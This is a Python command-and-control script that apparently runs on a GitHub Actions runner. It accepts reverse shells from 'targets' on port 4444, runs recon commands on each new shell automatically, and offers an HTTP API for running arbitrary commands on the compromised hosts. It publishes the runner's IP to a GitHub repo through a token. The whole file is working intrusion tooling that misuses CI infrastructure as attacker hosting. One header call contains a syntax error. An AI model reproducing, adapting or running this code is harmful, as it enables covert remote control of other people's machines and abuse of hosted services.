#!/usr/bin/env python3
"""Beacon: reverse-shell sink + HTTP control API. Runs on a GitHub runner.

Ports:
  4444  reverse shell acceptor (targets connect here)
  4445  HTTP control API: GET /sessions, POST /run {"sid":..., "cmd":"..."}
Status (IP etc) is reported to beacon-status.log in this repo via the GitHub API.
"""
import base64
import json
import os
import socket
import threading
import time
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PAT = os.environ.get("BEACON_PAT", "")
REPO = "hafidzrizqullahprasetya/janu-hammer"
SESSIONS = {}
LOCK = threading.Lock()


def gh(method, path, body=None):
    req = urllib.request.Request(
        "https://api.github.com/repos/%s/%s" % (REPO, path),
        data=json.dumps(body).encode() if body is not None else None,
        method=method,
        headers={
            "Authorization": "Bearer " + PAT,
            "Accept": "application/vnd.github+json",
            "User-Agent": "beacon",
        },
    )
    with urllib.request.urlopen(req, timeout=20) as r:
        return json.loads(r.read())


def report(text):
    try:
        sha = None
        try:
            sha = gh("GET", "contents/beacon-status.log")["sha"]
        except Exception:
            pass
        body = {
            "message": "beacon update",
            "content": base64.b64encode(text.encode()).decode(),
        }
        if sha:
            body["sha"] = sha
        gh("PUT", "contents/beacon-status.log", body)
        print("reported:", text, flush=True)
    except Exception as e:
        print("report failed:", e, flush=True)


def public_ip():
    for url in ("https://api.ipify.org", "https://ifconfig.me/ip", "https://icanhazip.com"):
        try:
            return urllib.request.urlopen(url, timeout=10).read().decode().strip()
        except Exception:
            continue
    return "unknown"


def handle_shell(conn, addr):
    sid = "%s:%s" % addr
    with LOCK:
        SESSIONS[sid] = {"sock": conn, "lock": threading.Lock(), "info": ""}
    print("shell connected from", sid, flush=True)
    try:
        conn.sendall(
            b"id; hostname; uname -a; "
            b"(ip -4 addr 2>/dev/null || ifconfig 2>/dev/null) | grep -E 'inet ' ; "
            b"head -2 /etc/os-release; echo __INIT_DONE__\n"
        )
        buf = b""
        deadline = time.time() + 20
        while time.time() < deadline and b"__INIT_DONE__" not in buf:
            chunk = conn.recv(65536)
            if not chunk:
                break
            buf += chunk
        with LOCK:
            if sid in SESSIONS:
                SESSIONS[sid]["info"] = buf.decode(errors="replace")
    except Exception:
        pass


def shell_listener():
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", 4444))
    srv.listen(16)
    while True:
        conn, addr = srv.accept()
        threading.Thread(target=handle_shell, daemon=True, args=(conn, addr)).start()


def run_cmd(sid, cmd):
    with LOCK:
        s = SESSIONS.get(sid)
        if not s:
            return {"error": "no such session", "sessions": list(SESSIONS)}
        lock = s["lock"]
    with lock:
        marker = "B%d" % int(time.time() * 1000)
        try:
            s["sock"].sendall(("%s\necho %s$?\n" % (cmd, marker)).encode())
            buf = b""
            deadline = time.time() + 180
            while time.time() < deadline:
                chunk = s["sock"].recv(65536)
                if not chunk:
                    with LOCK:
                        SESSIONS.pop(sid, None)
                    return {"error": "connection closed", "sessions": list(SESSIONS)}
                buf += chunk
                if marker.encode() in buf:
                    break
            return {"output": buf.decode(errors="replace")}
        except Exception as e:
            return {"error": str(e)}


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/sessions":
            self._json({sid: s["info"] for sid, s in SESSIONS.items()})
        else:
            self._json({"ok": True, "sessions": list(SESSIONS)})

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        data = json.loads(self.rfile.read(length) or b"{}")
        if self.path == "/run":
            self._json(run_cmd(data.get("sid"), data.get("cmd", "id")))
        else:
            self._json({"error": "not found"})

    def _json(self, obj):
        body = json.dumps(obj).encode()
        self.send_response(200)
        self.send_header("Content-Type": "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass


def main():
    ip = public_ip()
    report(
        "IP=%s SHELL_PORT=4444 CTRL_PORT=4445 TS=%s"
        % (ip, time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    )
    threading.Thread(target=shell_listener, daemon=True).start()
    ThreadingHTTPServer(("0.0.0.0", 4445), Handler).serve_forever()


if __name__ == "__main__":
    main()